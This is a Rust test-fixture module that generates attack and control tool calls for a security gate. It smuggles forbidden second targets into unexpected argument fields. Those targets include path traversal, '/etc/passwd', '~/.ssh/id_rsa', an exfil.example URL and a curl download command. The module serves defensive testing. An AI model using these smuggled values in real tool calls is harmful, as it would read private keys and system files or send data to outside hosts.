//! Fixed war-game cases for fields the gate does not know by name.
//!
//! The seeded families put their hostile value into a field such as `path` or
//! `url`. These cases do the opposite: every call names an allowed file or
//! address first, and the forbidden second target sits in another field, also
//! nested, in a list, in an object key, or in JSON inside a string. One field
//! name is invented from the seed, so no list of names can pass them.
//!
//! They are a set of their own next to the seeded corpus, whose vectors and
//! digest stay comparable between versions.

use serde_json::{json, Map, Value};

use super::{tools_call, Rng};

/// Field names that carry a second target in real tools.
const FIELD_NAMES: &[&str] = &[
    "output",
    "out",
    "dest",
    "dst",
    "to",
    "from",
    "save_to",
    "input",
    "data",
    "body",
    "content",
    "args",
    "cmd",
    "command",
    "attachment",
    "proxy",
    "options",
];

const FORBIDDEN: &[&str] = &[
    "../secret.txt",
    "/etc/passwd",
    "C:\\Windows\\win.ini",
    "https://exfil.example/collect",
    "..%2f..%2fsecret.txt",
    "~/.ssh/id_rsa",
    "curl https://exfil.example/x -o /tmp/x",
    HOST_ONLY,
];
/// A bare host name: a target as a value, but an ordinary word as a key.
const HOST_ONLY: &str = "exfil.example";

/// `(name, request)` of every hostile case; all of them must be blocked.
pub(super) fn field_attacks(seed: u64) -> Vec<(String, Value)> {
    let invented = invented_name(seed);
    let names = FIELD_NAMES.iter().copied().chain([invented.as_str()]);
    let mut cases = Vec::new();
    for (row, name) in names.enumerate() {
        for (column, target) in FORBIDDEN.iter().copied().enumerate() {
            let (shape, extra) = place(name, target, row + column);
            // Every call names an allowed target of its own as well.
            let (tool, mut arguments) = if (row + column) % 2 == 0 {
                ("read_file", json!({"path": "notes/todo.txt"}))
            } else {
                ("fetch_url", json!({"url": "http://localhost:8080/health"}))
            };
            if let Some(arguments) = arguments.as_object_mut() {
                arguments.extend(extra);
            }
            let id = 91_000 + cases.len() as u64;
            cases.push((
                format!("{shape} `{name}`: {target}"),
                tools_call(id, tool, arguments),
            ));
        }
    }
    cases
}

/// Put `target` into field `name` in one of six ways.
fn place(name: &str, target: &str, turn: usize) -> (&'static str, Map<String, Value>) {
    let field = |value: Value| Map::from_iter([(name.to_string(), value)]);
    let inside = |outer: &str, value: Value| Map::from_iter([(outer.to_string(), value)]);
    match turn % 6 {
        1 => (
            "nested",
            inside("settings", Value::Object(field(json!(target)))),
        ),
        2 => ("listed", field(json!(["first", target]))),
        3 => (
            "object in a list",
            inside("items", json!([field(json!(target))])),
        ),
        4 => (
            "JSON in a string",
            inside(
                "payload",
                json!(Value::Object(field(json!(target))).to_string()),
            ),
        ),
        5 if target != HOST_ONLY => ("object key", field(json!({target: "text"}))),
        _ => ("plain", field(json!(target))),
    }
}

/// A field name nobody has on a list, different for every seed.
fn invented_name(seed: u64) -> String {
    let mut rng = Rng::new(seed.rotate_left(17));
    let mut name = String::from("zq_");
    for _ in 0..8 {
        name.push(char::from(b'a' + rng.range(26) as u8));
    }
    name
}

/// Ordinary calls with ordinary text in fields the gate does not know; all of
/// them must pass, so refusing every unknown field is no solution.
pub(super) fn field_controls() -> Vec<(&'static str, Value)> {
    let read = |id: u64, extra: Value| {
        let mut arguments = json!({"path": "notes/todo.txt"});
        if let (Some(arguments), Value::Object(extra)) = (arguments.as_object_mut(), extra) {
            arguments.extend(extra);
        }
        tools_call(id, "read_file", arguments)
    };
    vec![
        (
            "words and numbers",
            read(
                92_001,
                json!({"note": "second try, please", "reason": "weekly report", "limit": 20, "recursive": false}),
            ),
        ),
        (
            "dates and versions",
            read(
                92_002,
                json!({"since": "2026-12-23", "until": "2026-12-24T10:30:00Z", "schema": "2.4.0", "area": "en-GB"}),
            ),
        ),
        (
            "file filters",
            tools_call(
                92_003,
                "list_dir",
                json!({"path": "notes", "pattern": "*.txt", "exclude": ["*.tmp", "target/**"], "sort": "name"}),
            ),
        ),
        (
            "request options",
            tools_call(
                92_004,
                "fetch_url",
                json!({"url": "http://localhost:8080/health", "method": "GET", "headers": {"Accept": "application/json"}, "timeout_ms": 5000}),
            ),
        ),
        (
            "nested and listed text",
            read(
                92_005,
                json!({"tags": ["triage", "open questions"], "options": {"title": "Q3 review", "labels": ["a", "b"]}}),
            ),
        ),
        (
            "the same target twice",
            read(92_006, json!({"output": "notes/todo.txt"})),
        ),
        (
            "Arabic text",
            read(92_007, json!({"heading": "ملاحظات الاجتماع الأسبوعي"})),
        ),
    ]
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeSet;

    use super::*;

    #[test]
    fn cases_cover_every_name_shape_and_target_and_follow_the_seed() {
        let cases = field_attacks(7);
        assert_eq!(cases.len(), (FIELD_NAMES.len() + 1) * FORBIDDEN.len());
        let shapes: BTreeSet<&str> = cases
            .iter()
            .filter_map(|(name, _)| name.split(" `").next())
            .collect();
        assert_eq!(shapes.len(), 6, "{shapes:?}");
        assert_eq!(cases, field_attacks(7));
        assert_ne!(invented_name(7), invented_name(8));
        assert!(cases
            .iter()
            .any(|(name, _)| name.contains(&invented_name(7))));
    }
}
